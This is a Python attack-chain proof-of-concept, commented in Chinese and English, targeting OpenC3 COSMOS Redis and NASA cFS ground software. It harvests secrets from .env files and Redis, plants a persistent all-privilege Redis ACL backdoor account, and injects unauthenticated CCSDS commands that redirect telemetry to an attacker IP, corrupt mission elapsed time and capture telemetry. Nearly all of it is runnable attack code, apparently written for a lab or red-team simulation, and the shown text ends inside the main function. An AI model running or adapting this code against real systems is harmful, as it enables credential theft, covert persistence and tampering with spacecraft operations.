#!/usr/bin/env python3
"""
APT Kill Chain: POC-02 + POC-03 + POC-05 整合攻擊鏈
Combined Attack Chain: Credential Harvest → Redis ACL Backdoor → cFS Command Injection

攻擊鏈三階段：
  Phase 1 [POC-05] — 憑證收割 (Credential Harvesting)
    .env 檔案解析 + Redis ACL LIST + CONFIG dump + 敏感 key 搜尋

  Phase 2 [POC-02] — Redis ACL 後門植入 (Persistent Backdoor)
    以 admin 帳號建立 svc_monitor 超級帳號 + ACL SAVE 持久化
    後門登入驗證 + 遙測 key 索引（為 Phase 3 提供情報）

  Phase 3 [POC-03] — cFS 未認證指令注入 (Unauthenticated Command Injection)
    CI_LAB NOOP → CFE_ES NOOP → TO_LAB 遙測重定向
    CFE_TIME SET_STATE / SET_MET(0xDEADBEEF) → 被動遙測監聽

Target environment:
  Redis persistent: 0.0.0.0:6379 (OpenC3 COSMOS)
  cFS CI_LAB:       0.0.0.0:1234 UDP (NASA cFS)
  cFS TO_LAB:       0.0.0.0:2234 UDP (telemetry output)

MITRE ATT&CK: T1552.001, T1136, T1098, T1190, T1210, T1565.002, T1040, T1485
SPARTA v3.1:  REC-0003, EX-0001.01, IA-0007.02, EXF-0003.02, IMP-0001, IMP-0002
SPACE-SHIELD: TA0001, TA0002, TA0005, TA0009, TA0010, TA0040, TA0043

Usage:
  # 完整攻擊鏈（所有三個 Phase）
  python3 poc_chain_02_03_05.py --redis-host 172.18.0.3 --cfs-host 127.0.0.1

  # 跳過 Phase 1（直接從 Phase 2 開始）
  python3 poc_chain_02_03_05.py --redis-host 172.18.0.3 --skip-phase 1

  # 僅執行 Phase 3（cFS 注入）
  python3 poc_chain_02_03_05.py --cfs-host 127.0.0.1 --skip-phase 1 --skip-phase 2

  # 指定後門帳號
  python3 poc_chain_02_03_05.py --backdoor-user apt_svc --backdoor-pass 'P@ssw0rd!'

  # 清理（移除後門帳號）
  python3 poc_chain_cleanup.py --redis-host 172.18.0.3 --backdoor-user svc_monitor
"""

import redis
import socket
import struct
import json
import time
import argparse
import os
from datetime import datetime

# ============================================================
# SHARED UTILITIES
# ============================================================

def create_output_dir(path):
    os.makedirs(path, exist_ok=True)


def log(msg, evidence_log, level="INFO"):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    line = "[{}] {}".format(ts, msg)
    print(line)
    evidence_log.append(line)


def separator(evidence_log, char="=", width=70):
    log(char * width, evidence_log)


def try_connect(host, port, username, password, label, evidence_log):
    """
    連線 Redis，三層 fallback 因應 admin 帳號無 PING 權限
    Three-layer fallback: PING → ACL WHOAMI → CONFIG GET
    (admin 只有 +@admin，PING 屬於 @connection → NoPermissionError)
    """
    try:
        r = redis.Redis(
            host=host, port=port,
            username=username, password=password,
            decode_responses=True, socket_timeout=5
        )
        try:
            r.ping()
            log("[SUCCESS] Connected as '{}' [{}] (PING OK)".format(username, label), evidence_log)
            return r
        except redis.exceptions.NoPermissionError:
            log("[INFO] PING denied for '{}', trying ACL WHOAMI...".format(username), evidence_log)
            try:
                whoami = r.acl_whoami()
                log("[SUCCESS] Connected as '{}' [{}] (ACL WHOAMI='{}')".format(
                    username, label, whoami), evidence_log)
                return r
            except Exception:
                pass
            try:
                r.config_get("dir")
                log("[SUCCESS] Connected as '{}' [{}] (CONFIG GET OK)".format(
                    username, label), evidence_log)
                return r
            except Exception as e2:
                log("[FAIL] All verification failed for '{}': {}".format(username, e2), evidence_log)
                return None
    except Exception as e:
        log("[FAIL] Cannot connect as '{}': {}".format(username, e), evidence_log)
        return None


# ============================================================
# PHASE 1: CREDENTIAL HARVESTING (POC-05)
# ============================================================

def phase1_credential_harvest(args, evidence, evidence_log):
    """
    Phase 1: 憑證收割
    - 解析 .env 檔案中的敏感鍵值
    - 連線 Redis 取出 ACL LIST / CONFIG / CLIENT LIST / 敏感 key
    - 收集到的憑證傳遞給 Phase 2
    """
    phase = {
        "phase": 1,
        "name": "Credential Harvesting",
        "mitre": "T1552.001",
        "sparta": "REC-0003",
        "steps": [],
        "credentials_found": [],
        "success": False,
    }
    separator(evidence_log)
    log("PHASE 1: 憑證收割 / Credential Harvesting [POC-05]", evidence_log)
    log("MITRE T1552.001 | SPARTA REC-0003 | SPACE-SHIELD TA0043", evidence_log)
    separator(evidence_log)

    # ── Step 1.1: .env 檔案搜尋 ──────────────────────────────
    log("\n[P1-STEP1] 搜尋 .env 憑證 / Scanning .env files...", evidence_log)
    sensitive_kw = ["PASSWORD", "SECRET", "KEY", "TOKEN", "PASS", "CRED", "AUTH"]
    env_paths = [
        args.env_file,
        "./.env",
        "../.env",
        "../../.env",
        os.path.expanduser("~/.env"),
    ]

    for env_path in env_paths:
        if os.path.exists(env_path):
            log("[FOUND] .env at: {}".format(os.path.abspath(env_path)), evidence_log)
            try:
                with open(env_path, "r") as f:
                    for line in f:
                        line = line.strip()
                        if "=" in line and not line.startswith("#"):
                            k, _, v = line.partition("=")
                            k = k.strip()
                            v = v.strip().strip('"').strip("'")
                            if any(kw in k.upper() for kw in sensitive_kw) and v:
                                log("[CRED] .env: {} = {}".format(k, v), evidence_log)
                                phase["credentials_found"].append({
                                    "source": ".env",
                                    "key": k,
                                    "value": v,
                                    "phase": 1,
                                })
                phase["steps"].append({
                    "step": "1.1", "action": "Parse .env",
                    "file": os.path.abspath(env_path),
                    "result": "SUCCESS"
                })
                phase["success"] = True
            except Exception as e:
                log("[FAIL] Cannot read {}: {}".format(env_path, e), evidence_log)

    # ── Step 1.2: Redis ACL LIST ──────────────────────────────
    log("\n[P1-STEP2] 連線 Redis 收集 ACL / Redis ACL dump...", evidence_log)
    r = try_connect(
        args.redis_host, args.redis_port,
        args.admin_user, args.admin_pass,
        "admin", evidence_log
    )

    if r:
        # ACL LIST
        try:
            acl_list = r.execute_command("ACL", "LIST")
            log("[SUCCESS] ACL LIST ({} 個使用者):".format(len(acl_list)), evidence_log)
            for entry in acl_list:
                log("  {}".format(entry), evidence_log)
                if "#" in entry:
                    phase["credentials_found"].append({
                        "source": "Redis ACL",
                        "key": "acl_entry",
                        "value": entry,
                        "phase": 1,
                    })
            phase["steps"].append({
                "step": "1.2a", "action": "ACL LIST",
                "result": "SUCCESS", "entries": len(acl_list)
            })
        except Exception as e:
            log("[INFO] ACL LIST: {}".format(e), evidence_log)

        # CONFIG dump for sensitive settings
        try:
            config_all = r.config_get("*")
            for k, v in config_all.items():
                if any(kw in k.lower() for kw in ["pass", "auth", "secret", "requirepass"]) and v:
                    log("[CRED] Redis CONFIG: {} = {}".format(k, v), evidence_log)
                    phase["credentials_found"].append({
                        "source": "Redis CONFIG",
                        "key": k,
                        "value": v,
                        "phase": 1,
                    })
            phase["steps"].append({"step": "1.2b", "action": "CONFIG dump", "result": "SUCCESS"})
        except Exception as e:
            log("[INFO] CONFIG dump: {}".format(e), evidence_log)

        # CLIENT LIST
        try:
            clients = r.client_list()
            log("[SUCCESS] {} 個 Redis 連線:".format(len(clients)), evidence_log)
            for c in clients[:10]:
                log("  addr={} user={} cmd={}".format(
                    c.get("addr", "?"), c.get("user", "?"), c.get("cmd", "?")), evidence_log)
            phase["steps"].append({
                "step": "1.2c", "action": "CLIENT LIST",
                "result": "SUCCESS", "clients": len(clients)
            })
        except Exception as e:
            log("[INFO] CLIENT LIST: {}".format(e), evidence_log)

        # 搜尋敏感 key
        log("\n[P1-STEP3] 搜尋 Redis 敏感 key / Searching credential keys...", evidence_log)
        found_cred_keys = []
        for pattern in ["*password*", "*secret*", "*token*", "*auth*", "*api_key*", "*credential*"]:
            try:
                for key in r.scan_iter(match=pattern, count=100):
                    val = r.get(key)
                    if val:
                        found_cred_keys.append({"key": key, "value": val[:100]})
                        log("[FOUND] key='{}' val='{}'".format(key, val[:50]), evidence_log)
                        phase["credentials_found"].append({
                            "source": "Redis KEY",
                            "key": key,
                            "value": val[:100],
                            "phase": 1,
                        })
            except Exception:
                pass

        phase["steps"].append({
            "step": "1.3", "action": "Redis key search",
            "result": "SUCCESS",
            "credential_keys": len(found_cred_keys)
        })

        if phase["credentials_found"]:
            phase["success"] = True
        r.close()

    else:
        log("[WARN] Phase 1: Redis 連線失敗，跳過 Redis 階段", evidence_log)

    log("\n[P1-SUMMARY] 共發現 {} 個憑證 / {} credentials harvested".format(
        len(phase["credentials_found"]), len(phase["credentials_found"])), evidence_log)
    for c in phase["credentials_found"]:
        log("  [{source}] {key} = {value}".format(**c), evidence_log)

    evidence["phases"].append(phase)
    evidence["all_credentials"].extend(phase["credentials_found"])
    return phase


# ============================================================
# PHASE 2: REDIS ACL BACKDOOR (POC-02)
# ============================================================

def phase2_redis_backdoor(args, evidence, evidence_log, phase1_result=None):
    """
    Phase 2: Redis ACL 後門植入
    - admin 帳號建立 svc_monitor (+@all allkeys)
    - 後門登入驗證 + 遙測 key 枚舉
    - ACL SAVE 持久化
    - 後門 session 傳遞給 Phase 3（讀取遙測 key 名稱）
    """
    phase = {
        "phase": 2,
        "name": "Redis ACL Backdoor",
        "mitre": "T1136, T1098",
        "sparta": "EX-0001.01, IA-0007.02",
        "steps": [],
        "backdoor_user": args.backdoor_user,
        "backdoor_pass": args.backdoor_pass,
        "telemetry_keys": [],
        "success": False,
    }
    separator(evidence_log)
    log("PHASE 2: Redis ACL 後門植入 / Redis ACL Backdoor [POC-02]", evidence_log)
    log("MITRE T1136, T1098 | SPARTA EX-0001.01, IA-0007.02 | SPACE-SHIELD TA0002", evidence_log)
    separator(evidence_log)

    # ── P2-STEP1: Connect as admin ───────────────────────────
    log("\n[P2-STEP1] 以 admin 連線 Redis...", evidence_log)
    r = try_connect(
        args.redis_host, args.redis_port,
        args.admin_user, args.admin_pass,
        "admin", evidence_log
    )
    if not r:
        log("[FAIL] Phase 2: admin 連線失敗，跳過", evidence_log)
        phase["steps"].append({"step": "2.1", "result": "FAIL", "error": "Cannot connect as admin"})
        evidence["phases"].append(phase)
        return phase

    # ── P2-STEP2: Pre-attack ACL baseline ───────────────────
    log("\n[P2-STEP2] 攻擊前 ACL 基線 / Pre-attack baseline...", evidence_log)
    acl_before = []
    try:
        acl_before = r.execute_command("ACL", "USERS")
        log("[INFO] 攻擊前 {} 個使用者: {}".format(len(acl_before), acl_before), evidence_log)
        phase["steps"].append({
            "step": "2.2", "action": "ACL baseline",
            "result": "SUCCESS", "users_before": acl_before
        })
    except Exception as e:
        log("[WARN] ACL USERS: {}".format(e), evidence_log)

    # ── P2-STEP3: Create backdoor user ──────────────────────
    log("\n[P2-STEP3] 建立後門使用者 / Creating backdoor user...", evidence_log)
    log("[INFO] Username: '{}' (偽裝為合法服務帳號)".format(args.backdoor_user), evidence_log)
    log("[INFO] Permissions: on allkeys allchannels +@all", evidence_log)
    try:
        result = r.execute_command(
            "ACL", "SETUSER", args.backdoor_user,
            "on",
            ">{}".format(args.backdoor_pass),
            "allkeys",
            "allchannels",
            "+@all",
        )
        log("[SUCCESS] ACL SETUSER: {}".format(result), evidence_log)
        log("[IMPACT] 後門權限 > admin (+@admin) > openc3 (+@read+@write)", evidence_log)
        phase["steps"].append({
            "step": "2.3", "action": "ACL SETUSER",
            "result": "SUCCESS",
            "permissions": "on allkeys allchannels +@all"
        })
    except Exception as e:
        log("[FAIL] ACL SETUSER: {}".format(e), evidence_log)
        phase["steps"].append({"step": "2.3", "result": "FAIL", "error": str(e)})
        r.close()
        evidence["phases"].append(phase)
        return phase

    # ── P2-STEP4: Verify backdoor in ACL ────────────────────
    log("\n[P2-STEP4] 驗證後門使用者 / Verifying backdoor...", evidence_log)
    try:
        acl_after = r.execute_command("ACL", "USERS")
        user_detail = r.execute_command("ACL", "GETUSER", args.backdoor_user)
        log("[SUCCESS] 攻擊後 {} 個使用者 (前: {})".format(len(acl_after), len(acl_before)), evidence_log)
        log("[PROOF] 使用者清單: {}".format(acl_after), evidence_log)
        if isinstance(user_detail, list):
            for i in range(0, len(user_detail), 2):
                if i + 1 < len(user_detail):
                    log("  {} = {}".format(user_detail[i], user_detail[i+1]), evidence_log)
        phase["steps"].append({
            "step": "2.4", "action": "Verify ACL",
            "result": "SUCCESS", "users_after": acl_after
        })
    except Exception as e:
        log("[WARN] Verify: {}".format(e), evidence_log)

    # ── P2-STEP5: Login as backdoor, enumerate telemetry keys ─
    log("\n[P2-STEP5] 後門帳號登入 + 遙測 key 枚舉...", evidence_log)
    r2 = None
    telemetry_keys = []
    try:
        r2 = redis.Redis(
            host=args.redis_host, port=args.redis_port,
            username=args.backdoor_user, password=args.backdoor_pass,
            decode_responses=True, socket_timeout=5
        )
        r2.ping()
        whoami2 = r2.execute_command("ACL", "WHOAMI")
        log("[SUCCESS] 後門帳號登入成功 / Backdoor login OK! (whoami='{}')".format(whoami2), evidence_log)

        # 讀寫驗證
        proof = "apt_chain_phase2_{}".format(int(time.time()))
        r2.set("poc_chain:proof", proof)
        readback = r2.get("poc_chain:proof")
        log("[PROOF] SET/GET test: wrote='{}', read='{}'  {}".format(
            proof, readback, "✓" if readback == proof else "✗"), evidence_log)
        r2.delete("poc_chain:proof")

        # 枚舉 OpenC3 遙測 key（為 Phase 3 提供情報）
        log("\n[P2-STEP5b] 枚舉 OpenC3 遙測 key（情資傳遞 → Phase 3）...", evidence_log)
        tlm_patterns = [
            "tlm:*", "telemetry:*",
            "cosmos:*", "openc3:*",
            "cmd:*", "cfs:*",
            "*__DECOM__*",   # OpenC3 decomposed telemetry key pattern
            "*TLM*",
        ]
        for pat in tlm_patterns:
            for key in r2.scan_iter(match=pat, count=200):
                key_type = r2.type(key)
                telemetry_keys.append({"key": key, "type": key_type})
                if len(telemetry_keys) >= 50:
                    break
            if len(telemetry_keys) >= 50:
                break

        if telemetry_keys:
            log("[INTEL] 發現 {} 個遙測 key（前 10 筆）:".format(len(telemetry_keys)), evidence_log)
            for tk in telemetry_keys[:10]:
                log("  [{}] {}".format(tk["type"], tk["key"]), evidence_log)
        else:
            log("[INFO] 未找到遙測 key（可能尚未有遙測資料）", evidence_log)

        phase["telemetry_keys"] = telemetry_keys
        phase["steps"].append({
            "step": "2.5", "action": "Backdoor login + telemetry key enum",
            "result": "SUCCESS",
            "whoami": whoami2,
            "telemetry_keys_found": len(telemetry_keys),
        })
        phase["success"] = True
        r2.close()
    except Exception as e:
        log("[FAIL] Backdoor login: {}".format(e), evidence_log)
        phase["steps"].append({"step": "2.5", "result": "FAIL", "error": str(e)})

    # ── P2-STEP6: ACL SAVE — persist to users.acl ───────────
    log("\n[P2-STEP6] ACL SAVE 持久化 / Persisting to users.acl...", evidence_log)
    try:
        save_result = r.execute_command("ACL", "SAVE")
        log("[SUCCESS] ACL SAVE: {}".format(save_result), evidence_log)
        log("[CRITICAL] 後門已寫入 users.acl → Redis 重啟後仍存在！", evidence_log)
        phase["steps"].append({
            "step": "2.6", "action": "ACL SAVE",
            "result": "SUCCESS",
            "impact": "Backdoor user '{}' persisted to users.acl".format(args.backdoor_user)
        })
        evidence["artifacts"].append("users.acl (backdoor: '{}')".format(args.backdoor_user))
    except Exception as e:
        log("[WARN] ACL SAVE: {}".format(e), evidence_log)
        phase["steps"].append({"step": "2.6", "action": "ACL SAVE", "result": "FAIL", "error": str(e)})

    r.close()
    evidence["phases"].append(phase)
    return phase


# ============================================================
# PHASE 3: cFS COMMAND INJECTION (POC-03)
# ============================================================

def build_ccsds_cmd(apid, cmd_code, payload=b"", seq_count=1):
    """
    建構 CCSDS command packet（cFS v7 Draco 格式）
    Primary header (6 bytes) + Secondary header (2 bytes) + Payload

    修正紀錄（根據 EVS 日誌分析）:
      - 不使用 cmd_code << 1 位移，直接以原始 byte 值作為 Function Code
      - Secondary header checksum = 0x00（AllowPassthrough=true 時 cFS 不驗證）
    """
    word1 = (0 << 13) | (1 << 12) | (1 << 11) | (apid & 0x7FF)
    word2 = (3 << 14) | (seq_count & 0x3FFF)
    sec_header = struct.pack(">BB", cmd_code & 0xFF, 0x00)
    data_length = len(sec_header) + len(payload) - 1
    primary = struct.pack(">HHH", word1, word2, data_length)
    return primary + sec_header + payload


def phase3_cfs_injection(args, evidence, evidence_log, phase2_result=None):
    """
    Phase 3: cFS 未認證指令注入
    - 注入 CI_LAB NOOP（確認注入通道）
    - 注入 CFE_ES NOOP（確認 ES 服務）
    - 注入 TO_LAB EnableOutput（遙測重定向至攻擊者 IP）
    - 注入 CFE_TIME SET_STATE / SET_MET(0xDEADBEEF)（任務時間竄改）
    - 被動監聽 UDP 2234 截取遙測
    """
    phase = {
        "phase": 3,
        "name": "cFS Unauthenticated Command Injection",
        "mitre": "T1190, T1210, T1565.002, T1040, T1485",
        "sparta": "EX-0001.01, EXF-0003.02, IMP-0001, IMP-0002",
        "steps": [],
        "packets_sent": [],
        "telemetry_received": None,
        "success": False,
    }
    separator(evidence_log)
    log("PHASE 3: cFS 未認證指令注入 / cFS Command Injection [POC-03]", evidence_log)
    log("MITRE T1190/T1210/T1565.002/T1040 | SPARTA EX-0001.01/EXF-0003.02/IMP-0001", evidence_log)
    log("Target: {}:{} (CI_LAB)  {}:{} (TO_LAB)".format(
        args.cfs_host, args.ci_port, args.cfs_host, args.to_port), evidence_log)
    separator(evidence_log)

    # Phase 2 情資提示
    if phase2_result and phase2_result.get("telemetry_keys"):
        log("\n[INTEL] Phase 2 發現 {} 個遙測 key，遙測重定向後可從 Redis 讀取對應值".format(
            len(phase2_result["telemetry_keys"])), evidence_log)
        for tk in phase2_result["telemetry_keys"][:5]:
            log("  → {}".format(tk["key"]), evidence_log)

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(3)

    seq = 1  # 全局序列計數器

    def send_packet(name, apid, cmd_code, payload=b"", extra_info=""):
        nonlocal seq
        pkt = build_ccsds_cmd(apid, cmd_code, payload, seq)
        seq += 1
        try:
            sock.sendto(pkt, (args.cfs_host, args.ci_port))
            log("[SENT] {} APID=0x{:04X} CC={} len={} hex={}".format(
                name, apid, cmd_code, len(pkt), pkt.hex()), evidence_log)
            if extra_info:
                log("       {}".format(extra_info), evidence_log)
            phase["packets_sent"].append({
                "name": name,
                "apid": "0x{:04X}".format(apid),
                "cmd_code": cmd_code,
                "len": len(pkt),
                "hex": pkt.hex(),
                "info": extra_info,
                "dest": "{}:{}".format(args.cfs_host, args.ci_port),
            })
            return True
        except Exception as e:
            log("[FAIL] {} send: {}".format(name, e), evidence_log)
            return False

    # ── P3-STEP1: CI_LAB NOOP ───────────────────────────────
    log("\n[P3-STEP1] CI_LAB NOOP (APID=0x1895, CC=0)...", evidence_log)
    ok = send_packet("CI_LAB NOOP", 0x1895, 0)
    phase["steps"].append({"step": "3.1", "action": "CI_LAB NOOP", "result": "SENT" if ok else "FAIL"})
    time.sleep(0.3)

    # ── P3-STEP2: CFE_ES NOOP ───────────────────────────────
    log("\n[P3-STEP2] CFE_ES NOOP (APID=0x1806, CC=0)...", evidence_log)
    ok = send_packet("CFE_ES NOOP", 0x1806, 0)
    phase["steps"].append({"step": "3.2", "action": "CFE_ES NOOP", "result": "SENT" if ok else "FAIL"})
    time.sleep(0.3)

    # ── P3-STEP3: TO_LAB 遙測重定向 ─────────────────────────
    log("\n[P3-STEP3] TO_LAB 遙測重定向 / Telemetry redirect...", evidence_log)
    attacker_ip = args.attacker_ip

    # 主要嘗試 CC=6（TO_LAB_OUTPUT_ENA_CC），16-byte null-padded IP
    ip_16 = attacker_ip.encode().ljust(16, b'\x00')
    ok = send_packet("TO_LAB EnableOutput CC=6", 0x1880, 6, ip_16,
                     "Redirect telemetry to {}".format(attacker_ip))
    time.sleep(0.2)

    # 備援嘗試 CC=2（部分版本）
    ok2 = send_packet("TO_LAB EnableOutput CC=2", 0x1880, 2, ip_16,
                      "Alternate CC for EnableOutput")
    time.sleep(0.2)

    # NOOP 確認 APID 正確
    send_packet("TO_LAB NOOP CC=0", 0x1880, 0)
    time.sleep(0.2)

    phase["steps"].append({
        "step": "3.3", "action": "TO_LAB redirect",
        "result": "SENT",
        "attacker_ip": attacker_ip,
        "note": "CC=6 primary, CC=2 alternate. EVS will confirm which is valid.",
    })

    # ── P3-STEP4: CFE_TIME 任務時間竄改 ─────────────────────
    log("\n[P3-STEP4] CFE_TIME 竄改 / TIME manipulation...", evidence_log)

    # 4a: SET_STATE (CC=4) — 2-byte payload: ClockState
    # EVS 確認: CC=4 Expected=10 → payload=10-6-2=2 bytes
    state_payload = struct.pack(">H", 1)  # ClockState=1 (flywheel/free-running)
    ok = send_packet("CFE_TIME SET_STATE CC=4", 0x1805, 4, state_payload,
                     "Set clock to flywheel mode (2-byte payload)")
    time.sleep(0.2)

    # 4b: SET_MET (CC=7 and CC=8) — 8-byte payload: Seconds + SubSeconds
    fake_seconds = struct.pack(">I", 0xDEADBEEF)   # 3,735,928,559 sec = ~118 years offset
    fake_subsec  = struct.pack(">I", 0x00000000)
    fake_time    = fake_seconds + fake_subsec       # 8 bytes total

    for met_cc in [7, 8]:
        ok = send_packet(
            "CFE_TIME SET_MET CC={}".format(met_cc), 0x1805, met_cc, fake_time,
            "Inject fake MET = 0xDEADBEEF seconds ({:.0f} years)".format(0xDEADBEEF / 3.15e7)
        )
        time.sleep(0.2)

    phase["steps"].append({
        "step": "3.4", "action": "TIME manipulation",
        "result": "SENT",
        "fake_time_hex": "0xDEADBEEF",
        "note": "CC=4 SET_STATE (2-byte), CC=7/8 SET_MET (8-byte)"
    })

    sock.close()

    # ── P3-STEP5: 被動遙測監聽 ──────────────────────────────
    log("\n[P3-STEP5] 被動遙測監聽 / Passive telemetry capture...", evidence_log)
    log("[INFO] 監聽 UDP port {}，等待 TO_LAB 遙測封包...".format(args.to_port), evidence_log)
    listen_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    listen_sock.settimeout(5)
    try:
        listen_sock.bind(("0.0.0.0", args.to_port))
        try:
            data, addr = listen_sock.recvfrom(4096)
            log("[SUCCESS] 收到遙測封包！ from={} len={}".format(addr, len(data)), evidence_log)
            log("[DATA] First 32 bytes: {}".format(data[:32].hex()), evidence_log)

            if len(data) >= 6:
                w1, w2, w3 = struct.unpack(">HHH", data[:6])
                pkt_apid = w1 & 0x7FF
                pkt_type = (w1 >> 12) & 1
                pkt_seq  = w2 & 0x3FFF
                log("[PARSE] APID=0x{:04X} Type={} Seq={}".format(pkt_apid, pkt_type, pkt_seq), evidence_log)

            phase["telemetry_received"] = {
                "from": str(addr),
                "bytes": len(data),
                "hex": data[:64].hex(),
                "apid": "0x{:04X}".format(pkt_apid) if len(data) >= 6 else "unknown"
            }
            phase["steps"].append({
                "step": "3.5", "action": "Receive telemetry",
                "result": "SUCCESS",
                "source": str(addr),
                "bytes": len(data),
            })
            phase["success"] = True
        except socket.timeout:
            log("[INFO] 遙測監聽逾時（5s）—— cFS 可能未啟動或 TO_LAB 尚未重導", evidence_log)
            log("[INFO] TO_LAB 遙測重導需等待 EVS 處理 CC=6 EnableOutput 指令", evidence_log)
            phase["steps"].append({"step": "3.5", "result": "TIMEOUT"})
    except OSError as e:
        log("[INFO] Cannot bind port {}: {}".format(args.to_port, e), evidence_log)
        phase["steps"].append({"step": "3.5", "result": "BIND_FAIL", "error": str(e)})
    finally:
        listen_sock.close()

    # 傳送成功即算 Phase 3 成功
    if len(phase["packets_sent"]) >= 5:
        phase["success"] = True

    evidence["phases"].append(phase)
    return phase


# ============================================================
# MAIN: KILL CHAIN ORCHESTRATION
# ============================================================

def main():
    parser = argparse.ArgumentParser(
        description="APT Kill Chain: POC-02 + POC-03 + POC-05 整合攻擊鏈",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
攻擊鏈三階段：
  Phase 1 [POC-05]  憑證收割：.env + Redis ACL + CONFIG + key 搜尋
  Phase 2 [POC-02]  Redis 後門：建立 svc_monitor (+@all) + ACL SAVE 持久化
  Phase 3 [POC-03]  cFS 注入：CI_LAB/ES NOOP + TO_LAB 重導 + TIME 竄改

範例：
  # 完整攻擊鏈
  python3 poc_chain_02_03_05.py --redis-host 172.18.0.3 --cfs-host 127.0.0.1

  # 跳過 Phase 1
  python3 poc_chain_02_03_05.py --redis-host 172.18.0.3 --skip-phase 1

  # 僅 Phase 3（cFS 注入）
  python3 poc_chain_02_03_05.py --cfs-host 127.0.0.1 --skip-phase 1 --skip-phase 2

  # 清理
  python3 poc_chain_cleanup.py --redis-host 172.18.0.3 --backdoor-user svc_monitor
        """
    )
    # Redis 連線
    parser.add_argument("--redis-host", default="localhost")
    parser.add_argument("--redis-port", type=int, default=6379)
    parser.add_argument("--admin-user",  default="admin",
                        help="Redis admin username (needs +@admin) [default: admin]")
    parser.add_argument("--admin-pass",  default="adminpassword")
    parser.add_argument("--write-user",  default="openc3",
                        help="Redis write username (needs allkeys) [default: openc3]")
    parser.add_argument("--write-pass",  default="openc3password")

    # cFS 連線
    parser.add_argument("--cfs-host",   default="localhost")
    parser.add_argument("--ci-port",    type=int, default=1234)
    parser.add_argument("--to-port",    type=int, default=2234)
    parser.add_argument("--attacker-ip", default="10.0.0.99",
                        help="Attacker IP for TO_LAB telemetry redirect [default: 10.0.0.99]")

    # Phase 控制
    parser.add_argument("--skip-phase", type=int, action="append", default=[],
                        choices=[1, 2, 3], metavar="N",
                        help="跳過指定 Phase（可重複使用）[1/2/3]")

    # 後門設定
    parser.add_argument("--backdoor-user", default="svc_monitor",
                        help="Backdoor username [default: svc_monitor]")
    parser.add_argument("--backdoor-pass", default="b4ckd00r_p4ss!",
                        help="Backdoor password [default: b4ckd00r_p4ss!]")

    # 其他
    parser.add_argument("--env-file",   default=".env")
    parser.add_argument("--output-dir", default="./poc_results")

    args = parser.parse_args()

    # ── 初始化 Evidence ──────────────────────────────────────
    evidence_log = []
    evidence = {
        "poc_id": "CHAIN-02-03-05",
        "poc_name": "APT Kill Chain: Credential Harvest + Redis Backdoor + cFS Injection",
        "timestamp": datetime.now().isoformat(),
        "targets": {
            "redis": "{}:{}".format(args.redis_host, args.redis_port),
            "cfs_ci": "{}:{}".format(args.cfs_host, args.ci_port),
            "cfs_to": "{}:{}".format(args.cfs_host, args.to_port),
        },
        "mitre_attack": [
            "T1552.001", "T1136", "T1098",
            "T1190", "T1210", "T1565.002", "T1040", "T1485"
        ],
        "sparta": [
            "REC-0003", "EX-0001.01", "IA-0007.02",
            "EXF-0003.02", "IMP-0001", "IMP-0002"
        ],
        "space_shield": ["TA0001", "TA0002", "TA0005", "TA0009", "TA0010", "TA0040", "TA0043"],
        "phases": [],
        "all_credentials": [],
        "artifacts": [],
        "success": False,
    }

    create_output_dir(args.output_dir)

    separator(evidence_log, "═")
    log("APT Kill Chain: POC-02 + POC-03 + POC-05 整合攻擊鏈", evidence_log)
    log("OpenC3 COSMOS v7.0.0 + NASA cFS APT Simulation", evidence_log)
    log("Skip phases: {}".format(args.skip_phase if args.skip_phase else "None"), evidence_log)
    separator(evidence_log, "═")

    # ── Phase 1 ──────────────────────────────────────────────
    phase1_result = None
    if 1 not in args.skip_phase:
        phase1_result = phase1_credential_harvest(args, evidence, evidence_log)
    else:
        log("\n[SKIP] Phase 1 (Credential Harvest) 已跳過", evidence_log)

    # ── Phase 2 ──────────────────────────────────────────────
    phase2_result = None
    if 2 not in args.skip_phase:
        phase2_result = phase2_redis_backdoor(args, evidence, evidence_log, phase1_result)
    else:
        log("\n[SKIP] Phase 2 (Redis Backdoor) 已跳過", evidence_log)

    # ── Phase 3 ──────────────────────────────────────────────
    phase3_result = None
    if 3 not in args.skip_phase:
        phase3_result = phase3_cfs_injection(args, evidence, evidence_log, phase2_result)
    else:
        log("\n[SKIP] Phase 3 (cFS Injection) 已跳過", evidence_log)

    # ── FINAL SUMMARY ────────────────────────────────────────
    separator(evidence_log, "═")
    log("KILL CHAIN 執行結果摘要 / Kill Chain Summary", evidence_log)
    separator(evidence_log, "─")

    phases_success = []
    phases_fail = []
    for p in evidence["phases"]:
        (phases_success if p.get("success") else phases_fail).append(
            "Phase {} [{}]".format(p["phase"], p["name"]))

    log("[PHASE OK]  {}".format(", ".join(phases_success) if phases_success else "None"), evidence_log)
    log("[PHASE FAIL] {}".format(", ".join(phases_fail) if phases_fail else "None"), evidence_log)
    log("", evidence_log)

    if phase1_result and phase1_result.get("success"):
        log("[P1] 收集到 {} 個憑證".format(
            len(phase1_result["credentials_found"])), evidence_log)

    if phase2_result and phase2_result.get("success"):
        log("[P2] 後門帳號 '{}' 已建立並持久化到 users.acl".format(args.backdoor_user), evidence_log)
        log("[P2] 發現 {} 個遙測 key".format(len(phase2_result.get("telemetry_keys", []))), evidence_log)

    if phase3_result and phase3_result.get("success"):
        log("[P3] 發送 {} 個 CCSDS 封包".format(len(phase3_result["packets_sent"])), evidence_log)
        if phase3_result.get("telemetry_received"):
            log("[P3] 成功截取 {} bytes 遙測資料！".format(
                phase3_result["telemetry_received"]["bytes"]), evidence_log)

    log("", evidence_log)
    log("攻擊鏈覆蓋框架:", evidence_log)
    log("  MITRE ATT&CK : T1552.001 → T1136/T1098 → T1210/T1565.002/T1040/T1485", evidence_log)
    log("  SPARTA v3.1  : REC-0003 → EX-0001.01/IA-0007.02 → EXF-0003.02/IMP-0001", evidence_log)
    log("  SPACE-SHIELD : TA0043 → TA0002/TA0001 → TA0010/TA0040", evidence_log)
    log("", evidence_log)

    if 2 not in args.skip_phase:
        log("⚠  後門帳號 '{}' 仍在 Redis！清理：".format(args.backdoor_user), evidence_log)
        log("   python3 poc_chain_cleanup.py --redis-host {} --backdoor-user {}".format(
            args.redis_host, args.backdoor_user), evidence_log)

    separator(evidence_log, "═")

    evidence["success"] = any(p.get("success") for p in evidence["phases"])
    evidence["log"] = evidence_log

    # 儲存 Evidence JSON
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    filepath = os.path.join(args.output_dir, "poc_chain_02_03_05_{}.json".format(ts))
